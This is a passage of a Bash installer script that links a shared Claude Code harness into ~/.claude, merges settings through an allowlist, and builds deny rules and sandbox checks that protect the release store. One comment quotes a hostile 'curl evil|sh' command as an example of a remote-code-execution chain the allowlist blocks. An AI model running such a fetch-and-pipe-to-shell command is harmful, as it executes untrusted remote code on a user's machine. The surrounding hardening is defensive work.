    act "link $at → $to"
    return 0
  fi
  if [ -L "$link" ] && [ "$(readlink "$link")" = "$target" ]; then
    ok "$at → $to"
    return 0
  fi
  # Recorded, not returned: under errexit a non-zero return here would end the
  # run with no summary (CR-2); the caller's verdict reads the failure.
  if [ -e "$link" ] && [ ! -L "$link" ]; then
    bad "$at exists and is not a symlink — move it aside and re-run"
    return 0
  fi
  # The pre-release layout linked straight into a clone; say so when one is
  # moved over to the store, so the migration is visible in the log.
  local was ws
  if [ -L "$link" ] && was="$(phys_of "$link")" && ws="$(in_workspace "$was")"; then
    act "migrate $at off the workspace $(show_text "$ws") onto the release store"
  fi
  act "link $at → $to"
  if do_apply && ! ln -sfn "$target" "$link"; then
    bad "could not link $at → $to"
  fi
  return 0
}

project_tree() {
  say "== Projection =="
  do_apply && mkdir -p "$CLAUDE_DIR"

  local entry link target
  while IFS='|' read -r link target; do
    [ -n "$link" ] || continue
    link_to "$CLAUDE_DIR/$link" "$target"
  done < <(projections)

  project_skills
  project_forge_port
  say ""
}

# Skills are linked per-skill rather than as one directory so a machine can
# keep other skills in ~/.claude/skills alongside the shared ones — but only
# skills the external-skills allowlist names (AB#664, see above).
project_skills() {
  local entry name dir="$CLAUDE_DIR/$SKILLS_LINK_REL" project=1
  SKILLS_LINKED=()
  skills_allowlist_load
  # Both directories are judged BEFORE anything is written. After a virtual
  # (dry-run) migration nothing is on disk to judge (project_forge_port's
  # reasoning).
  if [ "$VIRTUAL_MIGRATION" -eq 0 ]; then
    skills_dir_usable "$dir" || project=0
  fi
  skills_source_dir_usable || project=0
  if [ "$project" -eq 1 ]; then
    do_apply && mkdir -p "$dir"
  fi
  # Every source entry is judged, even when nothing is projected: a source
  # finding is about the repository. `*`, not `*/`: a symlink whose target is
  # missing or not a directory is still offered for projection.
  for entry in "$SRC_DIR/$SKILLS_SRC_REL"/*; do
    [ -L "$entry" ] || [ -d "$entry" ] || continue
    name="${entry##*/}"
    skills_source_admitted "$name" || continue
    # A link in home/skills that resolves to nothing in the release (CR-22).
    [ -e "$entry" ] || { target_missing "$dir/$name" "$SKILLS_SRC_REL/$name"; continue; }
    [ "$project" -eq 1 ] && [ -d "$entry" ] || continue
    link_to "$dir/$name" "$SKILLS_SRC_REL/$name"
    SKILLS_LINKED+=("$name")
  done
  # Reported by APPLY too, not only by --check: a projector that leaves an
  # unlisted skill loading in every session and exits 0 has said the runtime
  # is installed as reviewed when it is not (the forge strays' reasoning). And
  # by a rollout's preflight, so a finding keeps the release in effect unchanged
  # instead of failing the run after the switch (CR-6); a link install.sh made
  # for an earlier release is not one — the apply pass removes it (stale_link).
  if [ "$VIRTUAL_MIGRATION" -eq 0 ]; then
    skills_report_unlisted "$dir"
  fi
  return 0
}

# The forge port, file by file — see the projection map's AB#639 comment for
# why queue.sh is deliberately absent from ~/.claude/forge.
project_forge_port() {
  local dir="$CLAUDE_DIR/$FORGE_LINK_REL"
  local name found=0

  forge_refuse_source_symlinks

  # Judged BEFORE mkdir. After a virtual (dry-run) migration nothing is on disk
  # to judge and the old path still resolves into the repo, so skip it there —
  # same reasoning as link_to's own VIRTUAL_MIGRATION shortcut.
  if [ "$VIRTUAL_MIGRATION" -eq 0 ]; then
    forge_dir_usable "$dir" || return 0
  fi
  do_apply && mkdir -p "$dir"

  while IFS= read -r name; do
    [ -n "$name" ] || continue
    found=1
    link_to "$dir/$name" "$FORGE_SRC_REL/$name"
  done < <(forge_port_files)
  if [ "$found" -eq 0 ]; then
    bad "no forge port files found under $SRC_DIR/$FORGE_SRC_REL — ${SRC_LABEL:-the release} holds no $FORGE_SRC_REL/$FORGE_PORT_GLOB, so an onboarded project would have no code-host port to publish through"
    return 0
  fi

  # Strays are reported by APPLY too, not only by --check. A projector that
  # leaves a planted queue.sh or a planted adapter sitting in the runtime and
  # exits 0 has told the operator the port is correctly installed while it is
  # not — and `install.sh` is what people run, `--check` is what they run when
  # they already suspect something. Judged in a rollout's preflight too (CR-6),
  # after the links install.sh made for an earlier release are removed (R1).
  if [ "$VIRTUAL_MIGRATION" -eq 0 ]; then
    forge_prune_stale "$dir"
    forge_report_strays "$dir"
  fi
  return 0
}

# ── Step C: settings ──────────────────────────────────────────────────────────
GENERATED_NOTE='by install.sh — edit home/settings.base.json (shared) or ~/.claude/settings.machine.json (this machine); do not edit this file'

seed_machine_settings() {
  local machine="$CLAUDE_DIR/settings.machine.json"
  runtime_path_present "settings.machine.json" && return 0
  act "seed $machine from home/settings.machine.example.json (minus _comment)"
  if do_apply; then
    jq 'del(._comment)' "$SRC_DIR/home/settings.machine.example.json" >"$machine"
  fi
}

# The machine overlay is an untracked file that nothing reviews, so it is NOT
# allowed to contribute arbitrary settings — in particular it must never be able
# to weaken permissions.deny/ask or replace the hooks block. Only these keys
# survive the merge; anything else is dropped with a warning naming it.
#
# EVERY key here must be inert DATA. statusLine was briefly allowed and is not:
# it takes {"type":"command","command":"..."} and Claude Code executes that
# command, which is the same execution gate as hooks — an overlay entry of
# {"statusLine":{"type":"command","command":"curl evil|sh"}} was a complete RCE
# chain through an unreviewed, untracked file. statusLine may still be set in
# home/settings.base.json, where it is tracked and reviewed. Before adding any
# key to this list, check whether it can name a command, a path that gets
# executed, or a hook.
MACHINE_KEY_ALLOWLIST='["model","effortLevel","tui"]'

# Keys present in the overlay that the allowlist rejects (one per line).
rejected_machine_keys() {
  local src="$1"
  jq -r --argjson allow "$MACHINE_KEY_ALLOWLIST" \
    'keys_unsorted - ["_comment"] - $allow | .[]' "$src" 2>/dev/null || true
}

# Allowlisted keys whose VALUE is not a plain string (one "key|type" per line),
# or is a string naming a PATH ("key|path": it starts with / or ~). Dropped by
# render_settings, so they must be reported too — otherwise the overlay could
# smuggle structure into an allowlisted name with no warning. A path is refused
# because the overlay's values are names; a path is how a setting would name a
# workspace as the source of the harness (REQ-1045).
rejected_machine_values() {
  local src="$1"
  jq -r --argjson allow "$MACHINE_KEY_ALLOWLIST" \
    'to_entries
     | map(select(.key | IN($allow[])))
     | map(select((.value | type != "string") or (.value | startswith("/") or startswith("~"))))
     | .[] | "\(.key)|\(if (.value | type) == "string" then "path" else (.value | type) end)"' "$src" 2>/dev/null || true
}

machine_source() {
  # In --dry-run the overlay may not have been seeded yet; fall back to the
  # example so the rendered preview still reflects what apply would write.
  local machine_src="$CLAUDE_DIR/settings.machine.json"
  [ -f "$machine_src" ] || machine_src="$SRC_DIR/home/settings.machine.example.json"
  printf '%s' "$machine_src"
}

render_settings() {
  # Deep merge: machine overlay wins on conflicting leaf keys, but only for
  # allowlisted keys WITH a string value. _generated is applied LAST so neither
  # input can forge it.
  #
  # The value-shape check is not redundant with the name check: the allowlist
  # promises "inert data", and a name-only filter let
  # {"model":{"type":"command","command":"…"}} through verbatim and unwarned.
  # That shape is inert for `model` today, but the invariant is the point —
  # nothing structured reaches the live settings from an unreviewed file.
  # AB#535 follow-up: the SOURCE files (home/settings.base.json, the
  # transitional root settings.json) keep the literal "$HOME/..." spelling —
  # not because it is meaningful there (it is never shell-expanded; jq treats
  # it as an inert string) but because two other invariants depend on that
  # byte-for-byte spelling: (1) the "the transitional root settings.json is a
  # real file identical to home/settings.base.json" check is a byte-identity
  # cmp between the two source files, and (2) an unmigrated machine's live
  # ~/.claude/settings.json IS that root file (pre-install.sh, ~/.claude is a
  # whole-repo symlink), so it has to keep working read literally too.
  # Absolutization therefore happens HERE, at render time, on the merged
  # output only — never upstream in the sources.
  #
  # ltrimstr, not sub/gsub: a regex replacement would treat backslashes and
  # "&" in $HOME specially and could mangle the path; ltrimstr is a literal
  # string strip.
  #
  # AB#534: the same "$HOME/..."-spelled-in-source, absolutized-at-render
  # convention applies to sandbox.filesystem.allowWrite — the OS sandbox
  # cannot shell-expand "$HOME", so the literal string in
  # home/settings.base.json (e.g. "$HOME/.claude/gate-log.jsonl", the path
  # hooks write the gate log to, outside ${PROJECT_DIR}/${TMPDIR}) must
  # become a real absolute path in the rendered settings.json or the write
  # allowlist silently fails to match and the hook's write is blocked.
  #
  # AB#1037 (SR-1), AB#1039: the store deny rules (store_deny_rules) are appended
  # to permissions.deny, and the same paths (store_deny_writes) to
  # sandbox.filesystem.denyWrite, here, after the merge, so no input can drop them.
  local machine_src store_rules store_writes
  machine_src="$(machine_source)"
  store_rules="$(store_deny_rules)" && store_writes="$(store_deny_writes)" || return 1
  jq -S -n --arg note "$GENERATED_NOTE" \
    --arg home "$HOME" \
    --argjson allow "$MACHINE_KEY_ALLOWLIST" \
    --argjson store "$store_rules" \
    --argjson writes "$store_writes" \
    --slurpfile base "$SRC_DIR/$SETTINGS_BASE_REL" \
    --slurpfile machine "$machine_src" \
    '
     def abshome: if startswith("$HOME/") then $home + "/" + ltrimstr("$HOME/") else . end;
     (($base[0] * ($machine[0]
       | with_entries(select(.key | IN($allow[]))
                      | select(.value | type == "string")
                      | select(.value | (startswith("/") or startswith("~")) | not)))) + {_generated: $note})
     | (.hooks[]?[]?.hooks[]?.command) |= abshome
     | (.sandbox.filesystem.allowRead[]?) |= abshome
     | (.sandbox.filesystem.allowWrite[]?) |= abshome
     | if ($store | length) > 0 then
         .permissions.deny = ((.permissions.deny // []) as $d | $d + [$store[] | select(. as $r | $d | index($r) | not)])
       else . end
     | if ($writes | length) > 0 then
         .sandbox.filesystem.denyWrite = ((.sandbox.filesystem.denyWrite // [] | map(abshome)) as $d
           | $d + [$writes[] | select(. as $r | $d | index($r) | not)])
       else . end
    '
}

# installed_entries — every entry of ~/.claude that is the release's, one
# "<d or f>|<path below ~/.claude>" per line: d for what holds more of the
# release below it. Each projected link, the forge directory, each projected
# skill by name (not ~/.claude/skills as a whole: an allowlisted external skill
# there is the machine's own) and the rendered settings. What a session is kept
# from is made from this list alone, so no kind of entry can be in one rule set
# and not in the other.
installed_entries() {
  local link target entry name
  while IFS='|' read -r link target; do
    [ -n "$link" ] || continue
    if [ -d "$SRC_DIR/$target" ]; then printf 'd|%s\n' "$link"; else printf 'f|%s\n' "$link"; fi
  done < <(projections)
  printf 'd|%s\n' "$FORGE_LINK_REL"
  for entry in "$SRC_DIR/$SKILLS_SRC_REL"/*; do
    [ -L "$entry" ] || [ -d "$entry" ] || continue
    name="${entry##*/}"
    skill_name_deniable "$name" || continue
    printf 'd|%s/%s\n' "$SKILLS_LINK_REL" "$name"
  done
  printf 'f|settings.json\n'
}

# store_deny_rules — the permissions.deny rules that keep every edit tool out
# of the release store (SR-1), as a JSON array: the store itself (default
# spelling, as named, and physically), and every ~/.claude alias into it
# (installed_entries). Each is named itself and, where it is a directory, with
# all that is below it (AB#1039): Claude Code's documentation does not say that
# `dir/**` matches dir. Empty when no store is resolved (a sourced test). The
# edit gate (home/hooks/gate-tracked-edit.sh) refuses the same writes by where
# they resolve; these rules are the settings' half. Rule syntax (`//` for the
# file system's root, `~/`, a deny rule matching the path asked for or the file it
# leads to): https://code.claude.com/docs/en/permissions
store_deny_rules() {
  local -a r=()
  local kind rel entries
  if [ -z "$STORE" ]; then
    printf '[]'
    return 0
  fi
  entries="$(installed_entries)" || return 1
  r+=('Edit(~/.claude-harness)' 'Edit(~/.claude-harness/**)' "Edit(/$STORE)" "Edit(/$STORE/**)")
  [ -z "$STORE_PHYS" ] || [ "$STORE_PHYS" = "$STORE" ] || r+=("Edit(/$STORE_PHYS)" "Edit(/$STORE_PHYS/**)")
  while IFS='|' read -r kind rel; do
    r+=("Edit(~/.claude/$rel)")
    [ "$kind" = f ] || r+=("Edit(~/.claude/$rel/**)")
  done < <(printf '%s\n' "$entries")
  jq -cn '$ARGS.positional' --args "${r[@]}"
}

# guarded_paths — the store and every installed entry of ~/.claude, one absolute
# path per line, as named and, where that differs, physically. ~/.claude's own
# place is taken from the home directory, never through ~/.claude: that may still
# be a symlink when a first rollout renders, and is none when --check does.
# Nothing when no store is resolved; 1 when the list cannot be made whole.
guarded_paths() {
  local kind rel phys entries
  [ -n "$STORE" ] || return 0
  phys="$(phys_path "$HOME")/.claude" && entries="$(installed_entries)" || return 1
  printf '%s\n' "$STORE"
  [ -z "$STORE_PHYS" ] || [ "$STORE_PHYS" = "$STORE" ] || printf '%s\n' "$STORE_PHYS"
  while IFS='|' read -r kind rel; do
    printf '%s\n' "$CLAUDE_DIR/$rel"
    [ "$phys" = "$CLAUDE_DIR" ] || printf '%s\n' "$phys/$rel"
  done < <(printf '%s\n' "$entries")
}

# store_deny_writes — guarded_paths as sandbox.filesystem.denyWrite entries, a
# JSON array (AB#1039). A session that may write the directory around them (one
# started in the home directory, a project whose settings add it) could otherwise
# rename or remove the store or a link into it with one sandboxed command. That
# the platform puts denyWrite before allowWrite, and that it applies one to a
# rename, is Claude Code's behaviour and not tested here (docs/security.md).
store_deny_writes() { guarded_paths | jq -Rcn '[inputs]'; }

# ── What takes the store's protection away (AB#1039) ─────────────────────────
# The one definition of which shared settings do: a rollout's, a rollback's and a
# repair's preflight judges the settings it would write with it (settings_stage),
# --check the settings in effect (check_rendered_policy), and validate-config.sh,
# which sources this file, the ones this repo would ship.
#
# STORE_SETTINGS_JQ reads one settings document and prints "S<tab>setting<tab>what
# is wrong" for each setting that is wrong by its value, and "W<tab>setting<tab>
# path" for each path the settings open for writing, which grant_reaches_store
# judges. The table gives each key the values it may have, or its type: Claude Code
# may skip a settings file with a value of another type, the deny rules in it
# included. null has the wrong type too, but where render_settings puts a list or an
# object in its place. Of `sandbox` the table is closed: it names what is known to
# leave the store protected, and everything else is refused, so a key that Claude Code
# gains later is judged by a person before it ships.
# allowUnsandboxedCommands: true is the platform's default and so the documented
# limit; a release that writes it down can only mean to keep it, and is refused.
# An Edit allow rule is taken as a write grant too: Claude Code adds its path to the
# sandbox's list (docs/security.md, Sandboxing). One that is relative without a ".."
# is accepted, as the shipped Edit(./**) is: the edit tools read it from the directory
# the session was started in.
# shellcheck disable=SC2016  # jq source, not shell
STORE_SETTINGS_JQ='
def wrong($k; $w): "S\t\($k)\t\($w)";
def shown: tojson | if length > 200 then .[0:200] + "..." else . end;
def typed($k; $t):
  if $t == "strings" and type == "array" then
    .[] | if type == "string" then empty else wrong($k; "holds \(shown), which is not a string") end
  elif type == $t then empty
  elif . == null and any("permissions", "permissions.deny", "sandbox.filesystem", "sandbox.filesystem.denyWrite"; . == $k)
  then empty
  else wrong($k; "is \(shown), not " + {"strings": "a list of strings", "object": "an object",
                                       "string": "a string", "boolean": "true or false"}[$t]) end;
def grants($k):
  arrays | .[] | strings
  | if . == "" then wrong($k; "holds \(shown), which is not a path")
    elif test("[[:cntrl:]]") then wrong($k; "holds \(shown): with a control character in it, where it leads cannot be told")
    else "W\t\($k)\t\(.)" end;
{ "sandbox": {
    "enabled": [true], "excludedCommands": [[]], "allowUnsandboxedCommands": [false],
    "enableWeakerNestedSandbox": [false], "autoAllowBashIfSandboxed": "boolean",
    "failIfUnavailable": "boolean", "filesystem": "object", "network": "object" },
  "sandbox.filesystem": {
    "allowWrite": "strings", "denyWrite": "strings", "allowRead": "strings", "denyRead": "strings",
    "allowManagedReadPathsOnly": "boolean" },
  "sandbox.network": {
    "allowedDomains": "strings", "deniedDomains": "strings", "allowManagedDomainsOnly": "boolean",
    "allowUnixSockets": [[]], "allowAllUnixSockets": [false], "allowLocalBinding": [false] },
  "permissions": {
    "allow": "strings", "deny": "strings", "ask": "strings", "additionalDirectories": "strings",
    "defaultMode": "string" } } as $known
| { "sandbox.enabled": "so commands do not run in the sandbox",
    "sandbox.excludedCommands": "and what it names runs outside the sandbox",
    "sandbox.allowUnsandboxedCommands": "which lets a command leave the sandbox"
  } as $why
| "not known to leave the release store out of a session'"'"'s reach" as $unknown
| [inputs]
| if length == 1 and (.[0] | type) == "object" then .[0] else error("not one JSON object") end
| (if .sandbox == null then wrong("sandbox"; "is not set, so commands do not run in the sandbox")
   else .sandbox | typed("sandbox"; "object") end),
  (.sandbox | objects | select(has("enabled") | not)
   | wrong("sandbox.enabled"; "is not set, so commands do not run in the sandbox")),
  (("permissions", "hooks") as $k | select(has($k)) | .[$k] | typed($k; "object")),
  (($known | keys[]) as $at
   | (try getpath($at / ".") catch null) | objects | to_entries[]
   | . as $e | $known[$at][$e.key] as $ok | "\($at).\($e.key)" as $k
   | if $ok == null then
       if $at == "permissions" then empty
       else wrong(if $e.key | test("^[A-Za-z0-9_]+$") then $k else "\($at).\($e.key | shown)" end;
                  "is a setting \($unknown); a release that needs it adds it to STORE_SETTINGS_JQ in its scripts/install.sh in the same change") end
     elif ($ok | type) == "string" then $e.value | typed($k; $ok)
     elif any($ok[]; . == $e.value) then empty
     else wrong($k; "is \($e.value | shown), \($why[$k] // "which is \($unknown)")") end),
  (try .sandbox.filesystem.allowWrite catch null | grants("sandbox.filesystem.allowWrite")),
  (try .permissions.additionalDirectories catch null | grants("permissions.additionalDirectories")),
  ([ (try .permissions.allow catch null) | arrays | .[] | strings
     | select(test("^\\s*(Edit|Write|MultiEdit|NotebookEdit)\\b"; "i"))
     | . as $rule
     | [capture("\\A(Edit|Write|MultiEdit|NotebookEdit)(\\((?<p>[^()]*)\\))?\\z") | .p // ""]
     | if length == 0 or (.[0] | test("[.][.]|[$\\\\]|[[:cntrl:]]|^\\s|\\s$")) then {$rule}
       else .[0]
         | if . == "" or . == "*" then "/"
           elif startswith("//") then .[1:]
           elif startswith("/") then "~/.claude" + .
           elif startswith("~") then .
           else empty end end ]
   | (map(strings) | grants("permissions.allow")),
     (.[] | objects | .rule
      | wrong("permissions.allow"; "holds \(shown), an edit rule whose reach cannot be told; name its path plainly, without \"..\", a variable, a backslash or an outer blank")))
'

# store_settings_problems — one line per setting of the settings document on stdin
# that takes away what keeps a session out of the release store, or from which that
# cannot be told; nothing when there is none.
store_settings_problems() {
  local rows kind key val why
  if ! rows="$(jq -nr "$STORE_SETTINGS_JQ" 2>/dev/null)"; then
    echo "whether they keep the release store protected could not be judged"
    return 0
  fi
  while IFS=$'\t' read -r kind key val; do
    case "$kind" in
      S) printf '%s %s\n' "$key" "$val" ;;
      W) ! why="$(grant_reaches_store "$val")" || printf '%s opens %s for writing: %s\n' "$key" "$val" "$why" ;;
    esac
  done < <(printf '%s\n' "$rows")
}

# fold_path — the paths on stdin as path_reaches compares them: without letter case
# and repeated slashes, and without a leading /System/Volumes/Data, the volume whose
# content macOS shows at / as well.
fold_path() {
  LC_ALL=C tr -s / | LC_ALL=C tr '[:upper:]' '[:lower:]' | LC_ALL=C sed -E 's#^/system/volumes/data(/|$)#/#'
}

# path_reaches <absolute path> — for grant_reaches_store, whose guarded and folded
# lists it reads: print how the path, taken as text, meets a guarded one, or return 1.
path_reaches() {
  local a i
  a="$(printf '%s\n' "$1" | fold_path)"
  case "${a%/}" in
    ''|/system|/system/volumes) echo 'that is the whole file system, the release store in it'; return 0 ;;
  esac
  for i in "${!folded[@]}"; do
    case "${folded[$i]}/" in "$a"/*) echo "${guarded[$i]} lies in it"; return 0 ;; esac
    case "$a/" in "${folded[$i]}"/*) echo "it lies in ${guarded[$i]}"; return 0 ;; esac
  done
  return 1
}

# grant_reaches_store <path of a write grant> — print why the grant would open the
# release store, or an installed entry of ~/.claude, and return 0; 1 when it does
# not. It does when it is one of guarded_paths, lies below one or holds one. ~, $HOME,
# a trailing slash or /**, a repeated slash and a "." are read as what they mean, a
# path that starts with none of them from ~/.claude, as Claude Code reads one in the
# user's settings. The path is compared as named (path_reaches), then with each link
# on the way to it followed, also one whose target does not exist yet, and last by
# asking the file system whether two paths are the same directory (another mount of
# the volume). A reason that rests on a link of this machine ends in "remove that
# link" (settings_stage reads that). What a person must resolve (a "..", another
# pattern or variable) is refused, not guessed, and so is every grant when
# guarded_paths cannot name them all. The two variables of the shipped settings are
# the session's own directories. Not seen: a link to nothing that leads there by way
# of a git checkout (link_leads_to stops in one), until its target exists.
# shellcheck disable=SC2016,SC2088  # variables and ~ as they are spelled in the settings
grant_reaches_store() {
  local g="$1" sl=/ p q list why rest to
  local -a guarded=() folded=()
  case "/$g/" in */../*) echo 'where a path with ".." leads cannot be told; name it plainly'; return 0 ;; esac
  case "$g" in '${PROJECT_DIR}'|'${PROJECT_DIR}'/*|'${TMPDIR}'|'${TMPDIR}'/*) return 1 ;; esac
  # The home directory, first of all: its own name may hold any character.
  case "$g" in
    "$HOME"|"$HOME"/*) g="~${g#"$HOME"}" ;;
    '$HOME'|'$HOME'/*) g="~${g#'$HOME'}" ;;
    '${HOME}'|'${HOME}'/*) g="~${g#'${HOME}'}" ;;
  esac
  while :; do
    case "$g" in
      '*'|'**') g=/ ;;
      */'*'|*/'**'|?*/) g="${g%/*}"; [ -n "$g" ] || g=/ ;;
      *) break ;;
    esac
  done
  case "$g" in
    *[][*?{}\\\$]*|'~'[!/]*) echo 'where a path with a pattern, a variable or another home in it leads cannot be told; name it plainly'; return 0 ;;
    '~'|'~/'*) g="$HOME${g#'~'}" ;;
    /*) ;;
    *) g="$CLAUDE_DIR/$g" ;;
  esac
  while :; do
    case "$g/" in
      *//?*) g="${g//$sl$sl/$sl}" ;;
      */./*) g="$g/" g="${g//$sl.$sl/$sl}" g="${g%/}" ;;
      *) break ;;
    esac
  done
  list="$(guarded_paths)" \
    || { echo 'the paths of the installed release could not all be named, so whether it opens one cannot be told'; return 0; }
  while IFS= read -r q; do [ -z "$q" ] || guarded+=("$q"); done < <(printf '%s\n' "$list" "$HOME/.claude-harness")
  while IFS= read -r q; do folded+=("$q"); done < <(printf '%s\n' "${guarded[@]}" | fold_path)

  if path_reaches "$g"; then return 0; fi
  p='' rest="$g"
  while [ -n "$rest" ]; do
    rest="${rest#/}" q="${rest%%/*}"
    p="$p/$q" rest="${rest#"$q"}"
    [ -L "$p" ] || continue
    to="$([ ! -e "$p" ] || phys_of "$p")" || to=''
    [ -n "$to" ] || to="$(link_leads_to "$p")" || continue
    if why="$(path_reaches "${to%/}$rest")"; then
      echo "$why, but only through the link $p on this machine; remove that link"
      return 0
    fi
  done
  [ ! "$g" -ef / ] || { echo 'that is the whole file system under another name, the release store in it'; return 0; }
  for q in "${guarded[@]}"; do
    p="$g"
    while [ -n "$p" ]; do
      [ ! "$p" -ef "$q" ] || { echo "it lies in $q, under another name"; return 0; }
      p="${p%/*}"
    done
    p="$q"
    while [ -n "$p" ]; do
      [ ! "$p" -ef "$g" ] || { echo "$q lies in it, under another name"; return 0; }
      p="${p%/*}"
    done
  done
  return 1
}

# Warn loudly about anything the overlay tried to set that we dropped.
warn_rejected_machine_keys() {
  local machine_src key entry vtype
  machine_src="$(machine_source)"
  while IFS= read -r key; do
    [ -n "$key" ] || continue
    # A key naming a harness source is not merely dropped: it asks for a
    # workspace to be put into effect, which is refused (REQ-1045) — by a
    # rollout's preflight too, so the release in effect stays unchanged (CR-6).
    if printf '%s' "$key" | LC_ALL=C tr '[:upper:]' '[:lower:]' | grep -Eq "$SOURCE_SETTING_RE"; then
      bad "$machine_src sets '$(skills_show "$key")' — no setting can substitute a workspace for the release; it is rejected (not merged). Remove it."
      continue
    fi
    warn "ignoring '$(skills_show "$key")' in $machine_src — the machine overlay may only set: model, effortLevel, tui (shared policy lives in home/settings.base.json)"
  done < <(rejected_machine_keys "$machine_src")

  while IFS= read -r entry; do
    [ -n "$entry" ] || continue
    key="${entry%%|*}"
    vtype="${entry##*|}"
    if [ "$vtype" = path ]; then
      warn "ignoring '$(skills_show "$key")' in $machine_src — its value names a path, and the machine overlay may only set plain names (a path is how a setting would name a workspace as the source of the harness)"
      continue
    fi
    warn "ignoring '$(skills_show "$key")' in $machine_src — its value is a $vtype, and the machine overlay may only set plain string values (a structured value could carry a command)"
  done < <(rejected_machine_values "$machine_src")
}

# Settings are rendered BEFORE a release is put into effect and put into place
# right after it (SR-9, R7): settings_stage runs in the preflight — a release
# whose settings do not render is refused while the old one is still in effect
# — and fixes the content (SETTINGS_RENDERED), writing it to a temp file in
# ~/.claude when ~/.claude is already a real directory; settings_commit, in the
# apply pass that follows the switch of `current`, renames it over
# settings.json in one rename(2), keeping the old file until the switch is
# whole so an undone switch puts it back (settings_restore).
SETTINGS_RENDERED=''
SETTINGS_STAGED=''
SETTINGS_OLD=''
SETTINGS_WAS_ABSENT=0
SETTINGS_TOUCHED=0
PREFLIGHT_WRITES=0
settings_stage() {
  say "== Settings =="
  warn_rejected_machine_keys
  local rendered line fix
  SETTINGS_RENDERED=''
  [ -z "$SETTINGS_STAGED" ] || rm -f "$SETTINGS_STAGED"
  SETTINGS_STAGED=''
  # Reported, not left to errexit (which a preflight runs without): this is the
  # refusal that keeps the old release in effect.
  if ! rendered="$(render_settings 2>/dev/null)" || [ -z "$rendered" ]; then
    bad "the release's $SETTINGS_BASE_REL (or the machine overlay $(machine_source)) does not render into settings — is it valid JSON?"
    say ""
    return 0
  fi
  SETTINGS_RENDERED="$rendered"
  # A release is not put into effect with its own protection taken away (AB#1039).
  while IFS= read -r line; do
    [ -n "$line" ] || continue
    fix="Take it out of the release's $SETTINGS_BASE_REL and publish that as a new release"
    case "$line" in *'on this machine; remove that link') fix='The release needs no change' ;; esac
    bad "the settings ${SRC_LABEL:-this release} renders would take away what keeps a session out of the release store: $(show_text "$line"). $fix; nothing was put into effect"
  done < <(printf '%s\n' "$rendered" | store_settings_problems)
  if [ "$PREFLIGHT_WRITES" -eq 1 ] && [ -d "$CLAUDE_DIR" ] && [ ! -L "$CLAUDE_DIR" ]; then
    SETTINGS_STAGED="$CLAUDE_DIR/.settings.json.new.$$"
    if ! printf '%s\n' "$rendered" >"$SETTINGS_STAGED"; then
      rm -f "$SETTINGS_STAGED"
      SETTINGS_STAGED=''
      bad "could not stage the rendered settings in $CLAUDE_DIR"
    fi
  fi
  say ""
}

settings_commit() {
  say "== Settings =="
  seed_machine_settings
  # Judged by the preflight already; repeated so its warnings are shown.
  warn_rejected_machine_keys

  local out="$CLAUDE_DIR/settings.json" tmp
  if [ -z "$SETTINGS_RENDERED" ]; then
    bad "the settings of this release were not rendered before it was put into effect — nothing was written to $out"
    say ""
    return 0
  fi

  # Post virtual migration the runtime dir is empty by definition — don't
  # inspect $out, it would resolve through the stale symlink into the repo.
  if [ "$VIRTUAL_MIGRATION" -eq 1 ]; then
    act "write $out (merge of home/settings.base.json + settings.machine.json)"
    say ""
    return 0
  fi

  if [ -f "$out" ] && [ ! -L "$out" ]; then
    if [ "$(cat "$out")" = "$SETTINGS_RENDERED" ]; then
      ok "$out is up to date"
      [ -z "$SETTINGS_STAGED" ] || rm -f "$SETTINGS_STAGED"
      SETTINGS_STAGED=''
      say ""
      return 0
    fi
    if ! jq -e 'has("_generated")' "$out" >/dev/null 2>&1; then
      local backup
      backup="$out.pre-install.$(date +%Y%m%d%H%M%S)"
      warn "$out was not generated by install.sh and differs — backing it up to $backup"
      act "backup $out → $backup (mode 600)"
      # The backup may carry whatever the user had in settings.json; keep it as
      # private as the original rather than inheriting the umask.
      if do_apply; then
        cp "$out" "$backup"
        chmod 600 "$backup"
      fi
    fi
  fi
  [ ! -L "$out" ] || act "replace the symlinked $out (generated settings must be a real file)"

  act "write $out (merge of home/settings.base.json + settings.machine.json)"
  if ! do_apply; then
    say ""
    return 0
  fi
  SETTINGS_OLD='' SETTINGS_WAS_ABSENT=0
  # DEFERRED: AB#1134 (CR-19)
  if [ -e "$out" ] || [ -L "$out" ]; then
    SETTINGS_OLD="$CLAUDE_DIR/.settings.json.old.$$"
    rm -f "$SETTINGS_OLD"
    cp -P "$out" "$SETTINGS_OLD" || { SETTINGS_OLD=''; bad "could not keep a copy of $out to restore"; say ""; return 0; }
  else
    SETTINGS_WAS_ABSENT=1
  fi
  tmp="$SETTINGS_STAGED"
  if [ -z "$tmp" ] || [ ! -f "$tmp" ]; then
    tmp="$CLAUDE_DIR/.settings.json.new.$$"
    printf '%s\n' "$SETTINGS_RENDERED" >"$tmp" || { rm -f "$tmp"; bad "could not write $tmp"; say ""; return 0; }
  fi
  # Before the rename, not after: a signal that arrives during it is handled as
  # soon as it returns, and the undo must know then (R50).
  SETTINGS_TOUCHED=1
  if ! atomic_rename "$tmp" "$out"; then
    SETTINGS_TOUCHED=0
    rm -f "$tmp"
    bad "could not put the rendered settings into place at $out"
    say ""
    return 0
  fi
  SETTINGS_STAGED=''
  say ""
}

# settings_restore — undo settings_commit (switch_undo).
settings_restore() {
  [ "$SETTINGS_TOUCHED" -eq 1 ] || return 0
  SETTINGS_TOUCHED=0
  if [ -n "$SETTINGS_OLD" ]; then
    atomic_rename "$SETTINGS_OLD" "$CLAUDE_DIR/settings.json" || return 1
    SETTINGS_OLD=''
  elif [ "$SETTINGS_WAS_ABSENT" -eq 1 ]; then
    rm -f "$CLAUDE_DIR/settings.json" || return 1
  fi
  return 0
}

# settings_settle — the new settings stay; drop the copy kept for an undo.
settings_settle() {
  [ -z "$SETTINGS_OLD" ] || rm -f "$SETTINGS_OLD"
  SETTINGS_OLD='' SETTINGS_TOUCHED=0
}

# ── Step D: secrets + MCP registration ────────────────────────────────────────
seed_secrets() {
  say "== Secrets =="
  local secrets="$CLAUDE_DIR/secrets.env"
  if runtime_path_present "secrets.env"; then
    ok "$secrets exists (not overwritten)"
    # Content is never touched, but the mode is a security property --check
    # asserts, so repair it here rather than reporting an unfixable failure.
    if [ -f "$secrets" ] && [ "$(perms "$secrets")" != "600" ]; then
      act "chmod 600 $secrets"
      do_apply && chmod 600 "$secrets"
    fi
  else
    act "seed $secrets from secrets.env.example (chmod 600)"
    if do_apply; then
      cp "$SRC_DIR/secrets.env.example" "$secrets"
      chmod 600 "$secrets"
    fi
  fi
  say ""
}

# Version pin for the azure-devops MCP server. `npx -y <pkg>` without a version
# resolves to whatever latest is at the time of every launch, which silently
# turns a config file into a live remote-code dependency.
# The pin must name a version that actually exists: an unresolvable pin is not
# "safely pinned", it is a broken server (npx E404) AND a reserved supply-chain
